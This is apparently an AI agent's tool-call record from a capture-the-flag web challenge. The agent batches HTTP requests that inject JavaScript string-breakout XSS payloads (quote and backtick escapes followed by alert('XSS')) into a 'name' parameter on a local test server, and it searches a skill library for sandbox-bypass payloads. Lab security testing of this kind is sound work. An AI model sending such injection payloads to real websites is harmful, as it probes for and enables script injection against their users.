# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"string_breakout_variants","next_movements":[{"id":"search_xss31_writeup","op":"done"},{"id":"test_form_post_urlencoded","op":"doing"}],"tool_compose_payload":"[\"call_id\":\"break_single_quote\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试单引号字符串逃逸:如果服务端将name值嵌入JS字符串字面量如 var x='\u003cpayload\u003e'; 则单引号+分号可逃逸执行alert('XSS')\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32801/page\",\"method\":\"GET\",\"query-params\":\"name=';alert('XSS\",\"timeout\":10,\"keyword\":\"XSS\",\"show-request\":\"yes\",\"redirect-times\":0}},{\"call_id\":\"break_double_quote\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试双引号字符串逃逸:如果服务端用双引号包裹payload如 var x=\\\"\u003cpayload\u003e\\\"\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32801/page\",\"method\":\"GET\",\"query-params\":\"name=\\\";alert(\\\"XSS\\\")\",\"timeout\":10,\"keyword\":\"XSS\",\"show-request\":\"yes\",\"redirect-times\":0}},{\"call_id\":\"break_template_literal\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试模板字符串逃逸:如果服务端用反引号包裹如 var x=`\u003cpayload\u003e` 则 ${' 或反引号可逃逸\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32801/page\",\"method\":\"GET\",\"query-params\":\"name=`;alert('XSS\",\"timeout\":10,\"keyword\":\"XSS\",\"show-request\":\"yes\",\"redirect-times\":0}},{\"call_id\":\"xss_skill_resource\",\"tool_name\":\"load_skill_resources\",\"call_intent\":\"从xss-testing技能中搜索js2py或sandbox bypass相关payload资源\",\"depends_on\":[],\"params\":{\"pattern\":\"sandbox|js2py|defineProperty|unconfigurable|escape.*string\"}}]"}
```

